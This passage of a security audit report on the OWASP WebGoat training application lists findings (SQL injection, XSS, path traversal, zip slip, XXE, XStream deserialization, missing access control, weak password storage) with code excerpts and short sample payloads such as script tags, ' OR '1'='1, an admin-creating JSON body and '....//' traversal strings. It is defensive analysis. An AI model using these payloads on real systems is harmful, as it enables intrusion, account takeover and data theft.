- **Explanation**: The constructor generates the admin password and immediately writes it to the application log. Base64 is not encryption; it is trivially reversible. Any user or process with access to the log file can decode the Base64 value, recover the plaintext password, and call `POST /LogSpoofing/log-bleeding` with `username=Admin` and the decoded password to bypass the authentication check. This is a concrete credential disclosure vulnerability that also risks broader exposure if logs are shipped to centralized log aggregation systems.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected XSS via unsanitized username output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
    return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
    return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The `username` request parameter is reflected into the `AttackResult.output` without HTML encoding. The only sanitization is replacing `\n` with `<br/>` and rejecting inputs containing `<p>` or `<div>`. An attacker can submit a payload such as `\n<script>alert(document.cookie)</script>admin`, which bypasses the blocklist and is rendered as HTML by the frontend. This allows arbitrary JavaScript execution in the context of the WebGoat application, potentially leading to session hijacking or further attacks against the user.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with fast SHA-256 and predictable static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-760
- **Evidence**:
```
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: The generated `userHash` is derived from the user's password using SHA-256 with a static, predictable, short salt. SHA-256 is a fast general-purpose hash and is not suitable for password storage. An attacker who obtains a `DisplayUser` object (for example through the missing access-control flaw this lesson demonstrates) can perform offline dictionary or brute-force attacks against the hash at high speed, especially because the salt is known/static and the username is not secret. This can lead to disclosure of user passwords, particularly if users reuse passwords elsewhere. A dedicated password hashing algorithm such as bcrypt, scrypt, or Argon2 with a unique random salt per user should be used instead.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded password salt constants
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password salts are hardcoded, predictable, and shared by all users. An attacker who obtains the source code (WebGoat is open source) knows the exact salt values, allowing offline password cracking with precomputed rainbow tables or dictionary attacks. Salts should be unique per user and generated with a CSPRNG. If these constants are used for password hashing in the lesson, they directly weaken password storage.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user listing exposes all users and password hashes
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50`
- **CWE**: CWE-862
- **Evidence**:
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: This endpoint has no authorization check, unlike `usersFixed()` which verifies `currentUser.isAdmin()`. Any caller who can reach the application can retrieve every user in the system. `DisplayUser` is constructed with the password salt, so the response exposes salted password hashes/material for all users, including administrators. Because the salt is hardcoded and shared, an attacker can perform offline password cracking and compromise accounts.

### [CRITICAL] Missing authorization on user creation allows arbitrary and admin account creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
    log.error("Error creating new User", ex);
    return null;
  }
}
```
- **Explanation**: The POST handler is mapped to both the normal and admin-fixed endpoints and performs no authorization check. Any user can create arbitrary accounts. Since `User` has an `admin` property (as shown by `currentUser.isAdmin()` in `usersFixed()`), and the request body is bound directly to the entity, an attacker can send JSON such as `{"username":"attacker","password":"attacker","admin":true}` to create an administrator account. This results in full privilege escalation and bypass of the access-control lesson fix.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view without any validation or allow-listing. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example` or `/OpenRedirect/realRedirect?url=//evil.example`. When a victim clicks it, the application responds with a 302 redirect to the attacker-controlled site. This enables phishing, credential theft, and bypassing URL-based security controls that trust the application’s origin.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in File Upload allows Arbitrary File Write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to construct the destination file without sanitization. An attacker can supply a value such as `../../../../tmp/pwned` or an absolute path to make the upload write outside the intended user directory. The `attemptWasMade()` check is performed only after the file has already been written, so it does not prevent the traversal. This results in arbitrary file creation/overwrite on the server, which can lead to code execution if a writable application file, cron job, or other sensitive file is overwritten.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal in filename sanitization allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The fix attempts to block path traversal by removing the exact string `"../"`. This is a one-pass, literal replacement that can be trivially bypassed with payloads such as `....//`, which becomes `../` after the replacement. For example, `....//....//....//....//tmp/pwned` is transformed into `../../../../tmp/pwned`. The resulting `fullName` is passed to the base upload handler and used as the destination file path, allowing an authenticated attacker to write files outside the intended upload directory. This can lead to arbitrary file creation/overwrite and, depending on where the file is written, remote code execution.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal in `id` parameter allows reading arbitrary `.jpg` files
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:99-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter checks the raw query string for `..` and `/`, but `request.getParameter("id")` returns the URL-decoded value. An attacker can bypass the filter by percent-encoding the traversal sequence, e.g. `id=..%2f..%2fpath-traversal-secret`. The decoded value becomes `../../path-traversal-secret`, and `new File(catPicturesDirectory, "../../path-traversal-secret.jpg")` resolves to `webGoatHomeDirectory/path-traversal-secret.jpg`. The subsequent `getName().contains("path-traversal-secret.jpg")` check is satisfied, so the endpoint returns the file contents. This allows an attacker to read the secret file and, more generally, any `.jpg` file on the server whose path is known.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip path traversal in ZIP extraction allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name `e.getName()` is used directly to construct the destination path without validating or sanitizing `../` sequences. An attacker can upload a ZIP containing entries such as `../../../../some/path/file` and `Files.copy` will write outside the temporary extraction directory. This is a classic Zip Slip vulnerability. It allows arbitrary file creation/overwrite on the server filesystem with the privileges of the WebGoat process, potentially leading to overwriting application files, configuration, or other sensitive data, and in many deployments can be escalated to remote code execution.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable authentication cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-105`
- **CWE**: CWE-565
- **Evidence**:
```
private AttackResult cookieLoginFlow(String cookieValue) {
  String cookieUsername;
  try {
    cookieUsername = EncDec.decode(cookieValue).toLowerCase();
  } catch (Exception e) {
    // for providing some instructive guidance, we won't return 4xx error here
    return failed(this).output(e.getMessage()).build();
  }
  if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
    }
    return failed(this)
        .feedback("spoofcookie.cookie-login")
        .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
        .build();
  }

  return failed(this).feedback("spoofcookie.wrong-cookie").build();
}
```
- **Explanation**: The `spoof_auth` cookie is the only proof of identity. The server decodes it and trusts the decoded username without verifying a signature, HMAC, or server-side session. Because `EncDec` is a reversible encoding, an attacker can encode `tom` and set the cookie to obtain the success result without knowing the password. This is a complete authentication bypass for the endpoint.

### [MEDIUM] Reflected XSS via unescaped decoded cookie value
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:99-102`
- **CWE**: CWE-79
- **Evidence**:
```
private static final String COOKIE_INFO =
    "Cookie details for user %s:<br />" + COOKIE_NAME + "=%s";
...
return failed(this)
    .feedback("spoofcookie.cookie-login")
    .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
    .build();
```
- **Explanation**: `cookieUsername` is derived from an attacker-controlled cookie and is inserted into an HTML format string without output encoding. The `COOKIE_INFO` string contains `<br />`, indicating the output is intended to be rendered as HTML. A cookie value that decodes to `<script>alert(document.cookie)</script>` will execute in the victim’s browser when the response is rendered. This can lead to cookie theft, session hijacking, or UI redressing.

### [LOW] Hardcoded credentials in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Plaintext passwords are embedded in the source code. Anyone with access to the source or a decompiled artifact can authenticate as `webgoat` or `admin`. Hardcoded secrets should not be used; in this lesson they are intentionally exposed, but the pattern is unsafe.

### [LOW] Authentication cookie missing HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74-77`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The authentication cookie is marked `Secure` but not `HttpOnly`, so it can be read by JavaScript. An attacker who can execute script in the application (for example via the XSS above) can steal the cookie value. `HttpOnly` should be set on authentication cookies as a defense-in-depth measure.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Reversible authentication cookie encoding with static salt (cookie spoofing)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-565
- **Evidence**:
```
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
public static String encode(final String value) {
  ...
  String encoded = value.toLowerCase() + SALT;
  encoded = revert(encoded);
  encoded = hexEncode(encoded);
  return base64Encode(encoded);
}
```
- **Explanation**: The “encoding” is a deterministic, fully reversible obfuscation (lowercase + static salt, reverse, hex, base64) with no keyed MAC or cryptographic signature. The salt is a single static value generated once per class load and is not secret: an attacker who obtains one valid encoded cookie and knows the corresponding plaintext can recover the salt, or can submit a chosen value and observe its encoding. Once the salt is recovered, the attacker can encode arbitrary values and forge authentication cookies (e.g., change the username to `admin`), leading to authentication bypass and session spoofing.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation in user-supplied input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

...

ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is passed directly as `accountName` and concatenated into a SQL query without parameterization or escaping. The resulting query is executed with a plain `Statement`, so an attacker can inject arbitrary SQL by submitting values such as `' OR '1'='1` or `' UNION SELECT ...`. This allows authentication bypass, unauthorized data extraction, and potentially modification or deletion of database contents depending on the database user's privileges. The `unionQueryChecker` only influences the success message and does not prevent injection.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection in `action_string` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL query without binding or validation. An attacker can submit input such as `' OR '1'='1` or `' UNION SELECT ... --` to break out of the `LIKE` clause and execute arbitrary SQL against the database. This allows unauthorized data extraction, modification, or deletion depending on the database user's privileges. The endpoint should use a `PreparedStatement` with a parameterized query instead of building SQL via string concatenation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query =
    connection.prepareStatement(
        queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
```
- **Explanation**: The `accountName` value originates from the `userid` request parameter (`@RequestParam String userid`) and is concatenated directly into the SQL query string. Although a `PreparedStatement` is used, only the `Login_Count` placeholder is safely bound via `setInt`; the `userid` portion is not parameterized. An attacker can supply a value such as `1 OR 1=1 --` to alter the query logic, retrieve all rows from `user_data`, bypass the intended check, and potentially read or modify other data depending on the database account's privileges. This is a classic SQL injection vulnerability.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in employee query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-62`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL query. An attacker can submit values such as `' OR '1'='1` to alter the WHERE clause and retrieve all employee records, bypass the intended authentication check, or use UNION-based injection to extract arbitrary data from the database. If the driver supports stacked queries, data modification/deletion is also possible.

### [MEDIUM] Reflected XSS via unescaped database output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Values returned by the SQL query are inserted into an HTML table without HTML-encoding. Because the query is attacker-controlled through the SQL injection above, an attacker can use a UNION SELECT to return a payload such as `<img src=x onerror=alert(1)>` in a column. The `output` field is rendered as HTML by the WebGoat frontend, resulting in script execution in the victim's browser.

### [MEDIUM] Reflected XSS via unescaped SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: SQL exception messages are inserted directly into HTML output without encoding. Database error messages often include the failing SQL statement, which contains attacker-controlled `name`/`auth_tan` values. By supplying input that causes a SQL syntax error and contains an HTML/script payload, the payload is reflected and executed when the output is rendered. The same behavior also leaks database error details to the client.

### [LOW] Sensitive authentication data written to logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-138`
- **CWE**: CWE-532
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The `log` method writes the full SQL query, including the user-supplied `auth_tan` authentication value, into the `access_log` table in plaintext. Anyone with read access to the log table or log files can harvest sensitive authentication tokens.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
SqlInjectionLesson8.log(connection, queryInjection);
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL query without parameterization or escaping. An attacker can inject arbitrary SQL through either parameter. Because the statement is executed on an updatable, scroll-sensitive `Statement` inside a transaction, the attacker can run DML such as `'; UPDATE employees SET salary=999999 WHERE auth_tan='3SL99A'; --` to modify employee salaries and bypass the intended integrity check. This can lead to unauthorized data modification, data exfiltration, and authentication/authorization bypass.

### [MEDIUM] Reflected XSS via SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: When the injected SQL causes a `SQLException`, the raw exception message is inserted into the HTML response without encoding. HSQLDB error messages commonly include the offending SQL statement or token, which contains attacker-controlled input from `name` or `auth_tan`. An attacker can submit a crafted value such as `<script>alert(document.cookie)</script>` to trigger a SQL syntax error and have the payload rendered as active HTML/JavaScript in the victim’s browser. This enables session hijacking, UI redressing, or further client-side attacks.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe XStream deserialization of attacker-controlled XML (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is taken directly from the HTTP request and passed to `XStream.fromXML()` without any XStream security framework or allowlist. XStream deserializes arbitrary classes from XML, so a remote attacker can submit a crafted XML document using known gadget chains (e.g., `java.beans.EventHandler`/`ProcessBuilder`) to execute arbitrary OS commands on the server. The attempted sanitization of `+`, CR/LF, and whitespace does not prevent this. The code even references CVE-2013-7285, confirming the intended exploit class. Impact is full remote code execution with the privileges of the WebGoat process.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS) in cart output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string and returned in the `AttackResult` output without any HTML encoding or sanitization. An attacker can submit a crafted value such as `<script>alert(document.cookie)</script>` (or any other HTML/JavaScript payload) in `field1`. When the response is rendered by the WebGoat frontend, the script executes in the victim’s browser session. The `XSS_PATTERN` check only decides whether the lesson is marked as solved; it does not neutralize the payload, and non-matching payloads are still reflected in the failure response. This enables session hijacking, UI redressing, or arbitrary actions on behalf of the victim.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection when securityEnabled is false
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-77`
- **CWE**: CWE-611
- **Evidence**:
```
protected Comment parseXml(String xml, boolean securityEnabled)
        throws XMLStreamException, JAXBException {
  var jc = JAXBContext.newInstance(Comment.class);
  var xif = XMLInputFactory.newInstance();

  // TODO fix me disabled for now.
  if (securityEnabled) {
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
  }

  var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: When `securityEnabled` is false (as the TODO indicates), `XMLInputFactory` is left with default settings that allow external DTDs and external entities. An attacker who can submit XML to this method can include a `DOCTYPE` with an external entity such as `file:///etc/passwd` or an internal URL. During JAXB unmarshalling, the entity is resolved, enabling local file disclosure and SSRF. The secure properties must be applied unconditionally, and DTDs should be disabled entirely if not required.

### [MEDIUM] Unrestricted internal entity expansion (billion laughs) even when securityEnabled is true
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74-77`
- **CWE**: CWE-776
- **Evidence**:
```
if (securityEnabled) {
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
}
```
- **Explanation**: The “secure” path only blocks external DTD/schema access. It does not disable DTD processing or set entity expansion limits. A malicious XML document can define deeply nested internal entities (e.g., “billion laughs”) and cause the parser to expand them into enormous strings, exhausting memory and CPU. This is a denial-of-service vulnerability in any endpoint that parses attacker-controlled XML. Fix by disabling DTDs (`XMLInputFactory.SUPPORT_DTD=false`) or by using a parser with entity expansion limits and `FEATURE_SECURE_PROCESSING`.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts a raw XML request body whenever `Content-Type` contains `application/xml` and passes it to `CommentsCache.parseXml` with `false`, which selects insecure XML parsing that does not disable DTDs or external entities. An attacker can send a crafted DOCTYPE with an external entity to read arbitrary local files (e.g. `file:///etc/passwd`) or perform SSRF via `http://` entities. The parsed entity value is stored in the `Comment` object and used by the lesson, enabling data exfiltration through the comment storage/response.

### [LOW] Stack trace disclosure in XML error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Any exception raised during XML parsing is returned to the client as a full Java stack trace. An attacker can intentionally send malformed XML to trigger this path and obtain internal class names, file paths, and line numbers, which aids further reconnaissance. Stack traces should be logged server-side and a generic error message returned to the user.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
@ResponseBody
public AttackResult createNewComment(
    @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
  ...
  var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts any request body and parses it as XML. The `false` argument disables secure XML parser settings, allowing DOCTYPE declarations and external entity resolution. An attacker can submit crafted XML containing an external entity to read arbitrary local files (e.g., `file:///etc/passwd`) or perform SSRF against internal services. The accompanying sample DTD endpoint even documents an out-of-band exfiltration pattern. Impact includes arbitrary file disclosure, internal network reconnaissance, and denial-of-service via entity expansion.

### [LOW] Stack trace disclosure in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: When XML parsing fails, the full Java stack trace is returned to the caller in the HTTP response. An attacker can intentionally trigger parse errors to obtain internal class names, file paths, and library versions, which aids further reconnaissance and exploitation. Impact is limited information disclosure.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [CRITICAL] Path Traversal in file upload allows arbitrary file write/delete
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled and is resolved against the per-user destination directory without any normalization or containment check. If the filename is absolute (e.g. `/tmp/evil`) or contains `../` (e.g. `../../../../tmp/evil`), `Path.resolve()` returns a path outside `destinationDir`. `Files.deleteIfExists()` then deletes that arbitrary path, and `Files.copy()` writes the uploaded content to it. Any authenticated WebWolf user can exploit this to overwrite application files, configuration, cron jobs, or other files writable by the server process, potentially achieving remote code execution. The filename must be constrained to a safe basename (e.g. `FilenameUtils.getName()`) and the final normalized path must be verified to stay within the user's directory.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-87`
- **CWE**: CWE-256
- **Evidence**:
```java
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: The `NoOpPasswordEncoder` performs no password hashing or encoding. Any password processed by this bean is stored or compared in plaintext. An attacker who obtains database access or logs password comparisons can directly recover user credentials. Password storage must use a strong, salted, adaptive hashing algorithm such as BCrypt.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Cross-Site Request Forgery protection is disabled for the entire application. Any state-changing endpoint, including the permitted `POST /files` and `POST /requests` endpoints, can be invoked by an attacker via a malicious webpage while an authenticated victim’s browser automatically sends the request. This can lead to unauthorized file uploads or other actions performed in the victim’s session.

### [HIGH] Unauthenticated access to file upload/download and password reset endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The configuration allows completely unauthenticated access to file upload, file download, and password reset endpoints. An attacker can upload arbitrary files, download files uploaded by other users, or interact with password-reset functionality without any authentication. This is a broken access control issue that can lead to disclosure of sensitive user files and abuse of server storage.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [CRITICAL] Account takeover via missing username uniqueness check in user registration
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-287
- **Evidence**:
```java
public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
}
```
- **Explanation**: `addUser()` is used for self-registration and saves a new `WebWolfUser` without checking whether the username already exists. Because `WebWolfUser` uses `username` as its identifier, Spring Data JPA’s `save()` performs an update when that username is already present. An attacker can register with an existing victim’s username and a password chosen by the attacker, overwriting the victim’s password and taking over the account.

### [HIGH] Path traversal via unsanitized username passed to `createUser()`
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:26`
